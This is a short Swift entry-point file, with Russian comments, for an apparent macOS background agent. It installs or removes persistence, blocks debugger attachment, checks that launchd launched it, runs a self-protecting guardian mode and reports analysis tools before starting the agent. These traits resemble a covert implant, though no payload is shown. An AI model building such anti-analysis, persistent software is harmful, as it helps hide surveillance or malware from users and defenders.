import Foundation

/// Точка входа. Флаги --install/--uninstall обрабатываются до проверки родителя,
/// --guardian поднимает режим стража, иначе — обычный агент.
let arguments = CommandLine.arguments

if arguments.contains("--install") { Persist.install(); exit(0) }
if arguments.contains("--uninstall") { Persist.uninstall(); exit(0) }

AntiAnalysis.denyAttach()
AntiAnalysis.ensureLaunchedByLaunchd()

if arguments.contains("--guardian") { Guardian().run() }

Log.info("\(Env.appName) bootstrap mode=\(Env.mode) bin=\(Env.binaryPath)")
AntiAnalysis.reportAnalyzers()
let agent = Agent()
agent.run()
